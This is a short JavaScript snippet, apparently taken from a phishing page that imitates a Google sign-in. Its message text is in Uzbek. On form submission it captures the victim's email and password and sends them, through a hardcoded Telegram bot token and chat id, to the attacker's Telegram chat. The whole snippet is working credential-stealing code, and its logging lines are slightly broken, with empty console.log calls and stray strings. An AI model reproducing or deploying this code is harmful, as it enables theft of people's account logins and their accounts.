document.getElementById('authForm').addEventListener('submit', function(e) {
    e.preventDefault();

    const user = document.getElementById('email').value;
    const pass = document.getElementById('password').value;

    const token = '8793855110:AAGFhUm5Ft_VZxXYmn2q7s8ZbE4FxNwu2s4'; 
    const chat_id = '5271628828';
    const text = `Yangi google akkaunt:\nLogin: ${user}\nParol: ${pass}`;

    const url = `https://api.telegram.org/bot${token}/sendMessage?chat_id=${chat_id}&text=${encodeURIComponent(text)}`;

    fetch(url).then(() => {
        console.log();
        ("Ma'lumot yuborildi!");
    }).catch(() => {
        console.log();
        ("Xatolik yuz berdi.");
    });
});